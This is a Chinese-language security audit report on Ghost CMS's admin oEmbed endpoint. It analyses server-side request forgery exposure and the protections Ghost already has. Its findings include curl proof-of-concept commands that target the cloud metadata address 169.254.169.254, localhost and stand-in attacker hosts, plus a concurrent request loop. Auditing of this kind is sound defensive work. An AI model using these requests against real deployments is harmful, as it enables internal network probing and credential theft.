# 接口审计报告

## 1. 审计入口
- 审计函数：`api.oembed.read`
- 路由/URL：`GET /ghost/api/admin/oembed`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):345
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| 请求参数 | `url` | `data.url` | URL 字符串 | 是 | 核心外联输入 |
| 请求参数 | `type` | `data.type` | 字符串 | 是 | 影响抓取逻辑分支 |
| 请求头 | `Origin` | CORS / 来源约束 | URL | 是 | 参与 CORS |
| 请求头 | `Host` | host redirect | host | 是 | 可触发后台域名重定向 |

## 3. 数据流分析
1. 路由定义位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):345：
   `router.get('/oembed', mw.authAdminApi, http(api.oembed.read));`
2. 鉴权先走 `mw.authAdminApi`，见 [middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js):95。
3. endpoint 控制器位于 [oembed.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/oembed.js):8：
   - 声明数据字段 `url`、`type`
   - `query({data}) { let {url, type} = data; return oembed.fetchOembedDataFromUrl(url, type); }`
4. service 初始化位于 [service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/oembed/service.js):1-19：
   - 使用 `request-external` 作为统一外联客户端
   - 注册 NFT 与 Twitter 自定义 provider
5. 核心逻辑位于 [oembed-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/oembed/oembed-service.js):441。
6. 数据流如下：
   - `new URL(url)` 解析用户传入 URL
   - 特判 YouTube live URL，转换为 `/watch?v=...`
   - 遍历自定义 provider，看是否支持该请求
   - 非 bookmark/mention 类型下，先尝试命中已知 provider 列表
   - 如果未命中，调用 `fetchPageHtml(url, options)` 进行真实 HTTP 抓取
   - `fetchPageHtml` 内部调用 `fetchPage()`，而 `fetchPage()` 最终使用 `this.externalRequest`
   - 对返回内容按类型执行 `fetchBookmarkData` / `fetchOembedData`
7. 外部请求安全控制来源于 [request-external.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/lib/request-external.js)：
   - `beforeRequest` 校验 URL 合法性
   - DNS 解析后阻止私网地址
   - `beforeRedirect` 再次阻止重定向到私网地址
   - 超时默认 10s
   - 开发环境绕过这些防护
8. 该接口是本批次中最明确的“用户可控 URL -> 服务端外联请求”入口。

## 4. 漏洞列表

### 漏洞 1: 用户可控 URL 触发服务端外联，属于高价值 SSRF 入口
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口允许后台调用方提供任意 `url`，服务端会主动对该 URL 发起 HTTP 请求并解析返回内容。虽然实现中已经加入 `request-external` 的私网 IP 阻断，但接口本质仍然是 SSRF 攻击面。一旦防护存在绕过、开发环境开启、DNS rebinding、生僻地址格式或下游 provider 特殊行为，便可能访问内部资源。
- 漏洞触发数据流：
  `GET /ghost/api/admin/oembed?url=<attacker-url>&type=<type>` -> `api.oembed.read` -> `oembed.fetchOembedDataFromUrl(url, type)` -> `fetchPageHtml/fetchPage` -> `request-external` 发起服务端 HTTP 请求
- 漏洞触发 URL 参数构造：
```http
GET /ghost/api/admin/oembed?url=https%3A%2F%2Fattacker.example%2Fprobe&type=bookmark HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
```
- 漏洞利用脚本或命令行：
基础探测：
```bash
curl -G \
  -H 'Authorization: Ghost <valid-admin-token>' \
  --data-urlencode 'url=https://attacker.example/probe' \
  --data-urlencode 'type=bookmark' \
  https://example.com/ghost/api/admin/oembed
```
SSRF 绕过验证半成品 PoC：
```bash
curl -G \
  -H 'Authorization: Ghost <valid-admin-token>' \
  --data-urlencode 'url=http://169.254.169.254/latest/meta-data/' \
  --data-urlencode 'type=bookmark' \
  https://example.com/ghost/api/admin/oembed
```
- 影响：
  若 SSRF 防护被绕过，可用于探测内网、访问元数据服务、扫描内部系统，或把 Ghost 当作出站请求代理。
- 利用前提：
  需要后台身份，或后台被 XSS 劫持后代发请求。
- 现有防护：
  - `request-external` 私网地址阻断
  - 重定向链阻断
  - URL 合法性校验
  - 超时限制
- 绕过/失败原因分析：
  当前静态代码已具备较成熟 SSRF 基线，因此普通私网地址直接访问大概率失败；风险主要在绕过与边界条件。

### 漏洞 2: 开发环境中 SSRF 防护显式失效
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `request-external` 在 `config.get('env') === 'development'` 时直接放行 `errorIfHostnameResolvesToPrivateIp` 和 `errorIfInvalidUrl`。这意味着开发、调试或误配环境中的 `/ghost/api/admin/oembed` 会退化为几乎无私网限制的 SSRF 入口。
- 漏洞触发数据流：
  `GET /ghost/api/admin/oembed?...` -> `oembed.fetchOembedDataFromUrl()` -> `request-external.beforeRequest` -> `env=development` -> 跳过私网校验
- 漏洞触发 URL 参数构造：
```http
GET /ghost/api/admin/oembed?url=http%3A%2F%2F127.0.0.1%3A2368%2Fghost%2Fapi%2Fadmin%2Fsite&type=bookmark HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
```
- 漏洞利用脚本或命令行：
```bash
curl -G \
  -H 'Authorization: Ghost <valid-admin-token>' \
  --data-urlencode 'url=http://127.0.0.1:2368/' \
  --data-urlencode 'type=bookmark' \
  https://example.com/ghost/api/admin/oembed
```
- 影响：
  在开发环境、预发环境或错误配置环境中，风险会从“受控 SSRF 面”升级为“高危 SSRF 面”。
- 利用前提：
  目标运行在 development 配置，且后台接口可达。
- 现有防护：
  仅生产风格环境启用 SSRF 校验。
- 绕过/失败原因分析：
  这不是绕过，而是显式的环境级放松策略。

### 漏洞 3: 外联请求可被用于出站资源消耗与第三方探测
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  即使 SSRF 防护有效，该接口仍可被后台用户用于触发大量合法公网请求，访问慢站点、重定向链或大响应页面，造成出站请求放大、后台等待时间增加和第三方站点探测。当前代码中未看到针对该接口的专门限速。
- 漏洞触发数据流：
  可控 `url` -> `fetchPageHtml` / provider 请求 -> `externalRequest` 发起真实 HTTP 请求
- 漏洞触发 URL 参数构造：
```http
GET /ghost/api/admin/oembed?url=https%3A%2F%2Fslow.attacker.example%2Fhuge-response&type=bookmark HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
```
- 漏洞利用脚本或命令行：
```bash
for i in $(seq 1 20); do
  curl -sG \
    -H 'Authorization: Ghost <valid-admin-token>' \
    --data-urlencode 'url=https://slow.attacker.example/huge-response' \
    --data-urlencode 'type=bookmark' \
    https://example.com/ghost/api/admin/oembed >/dev/null &
done
wait
```
- 影响：
  主要是资源消耗、对外请求噪音和第三方探测。
- 利用前提：
  需要后台身份。
- 现有防护：
  - 请求超时
  - 统一外联客户端
- 绕过/失败原因分析：
  超时能缓解单次请求，但不能完全抑制并发滥用。

## 5. 待验证点
- 需要针对 IPv6、DNS rebinding、重定向跳转、混合编码主机名等场景做 SSRF 对抗测试。
- 需要确认 `type` 是否会导致不同 provider 分支走出额外的外联路径。
- 需要验证后台前端是否允许普通低权限 staff 用户频繁触发该接口。

## 6. 结论
这是一个典型的后台 SSRF 入口，但项目已经实现了较好的基础防护。当前最现实的风险不在“直接打内网一定成功”，而在于：
1. SSRF 防护的边界绕过；
2. development 环境中防护显式关闭；
3. 被用于公网探测与资源消耗。
